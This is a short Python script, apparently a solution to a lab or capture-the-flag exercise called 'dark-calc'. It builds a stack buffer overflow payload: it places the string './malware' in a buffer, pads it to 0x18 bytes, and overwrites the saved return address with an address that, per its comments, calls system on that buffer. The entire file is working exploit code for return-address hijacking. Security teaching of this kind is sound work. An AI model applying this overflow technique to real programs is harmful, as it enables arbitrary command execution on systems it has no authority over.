#!/usr/bin/env python3
"""Task 1: dark-calc -> run ./malware by hijacking input()'s return address."""
import sys, struct

payload  = b'./malware\x00'               # command_buf 最终是 "./malware"
payload += b'A' * (0x18 - len(payload))   # 16(expression) + 8(saved rbp) = 0x18
payload += struct.pack('<Q', 0x401a6b)    # -> mov edi,command_buf ; call system

sys.stdout.buffer.write(payload)
